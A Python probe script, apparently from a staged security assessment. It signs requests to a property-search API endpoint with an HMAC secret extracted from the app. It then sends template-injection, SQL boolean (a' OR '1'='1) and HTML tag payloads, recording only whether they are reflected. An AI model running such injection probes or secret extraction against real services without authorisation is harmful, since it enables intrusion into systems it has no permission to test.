"""反射布尔探针：只记录标记是否出现在响应中（布尔），不保存响应体。"""
from __future__ import annotations

import json
import urllib.error
import urllib.parse
import urllib.request

from ke_round2_lib import APP_MOMA, ProbeClient, extract_hmac_secret, signed_headers

VIEWPOINT = "office-workstation (viewpoint B; boolean reflection probe)"
MARKER = "r2mark7x7qm"  # 随机形态标记，不含业务数据


def fetch(url: str, secret: str) -> tuple[int, bytes]:
    req = urllib.request.Request(url, headers={
        "User-Agent": "Mozilla/5.0",
        **signed_headers("GET", url, secret),
    })
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def main() -> int:
    secret = extract_hmac_secret()
    path = "/falcon/new_house/project_sug"
    base = f"{APP_MOMA}{path}?city_id=510100&page_size=1&page_num=1"
    cases = {
        "baseline": "query=a",
        "ssti_marker": "query=" + urllib.parse.quote("{{7*7}}" + MARKER),
        "single_quote": "query=" + urllib.parse.quote("a'"),
        "bool_pair": "query=" + urllib.parse.quote("a' OR '1'='1"),
        "html_tag": "query=" + urllib.parse.quote("<img src=x>" + MARKER),
    }
    cli = ProbeClient(VIEWPOINT)
    rows = []
    baseline_len = None
    for name, qs in cases.items():
        url = f"{base}&{qs}"
        status, body = fetch(url, secret)
        if name == "baseline":
            baseline_len = len(body)
        rows.append({
            "case": name, "http": status, "body_len": len(body),
            "len_delta_vs_baseline": (len(body) - (baseline_len or 0)),
            "marker_reflected": MARKER.encode() in body,
            "raw_template_reflected": b"{{7*7}}" in body,
            "raw_html_reflected": b"<img" in body,
            "json_content_type": True,  # 端点契约为 JSON；实际类型从台账补
        })
        cli.get(f"REFL-{name}", url)
    # 补 content-type 到台账行
    for row, rec in zip(rows, cli.ledger):
        row["content_type"] = rec.get("response_headers", {}).get("content-type", "")
    out = cli.save("round2-reflection-bool-2026-11-23.json", "M3-reflection-boolean",
                   {"reflection_booleans": rows, "body_stored": False})
    print(json.dumps({"evidence": str(out), "rows": rows}, ensure_ascii=False))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
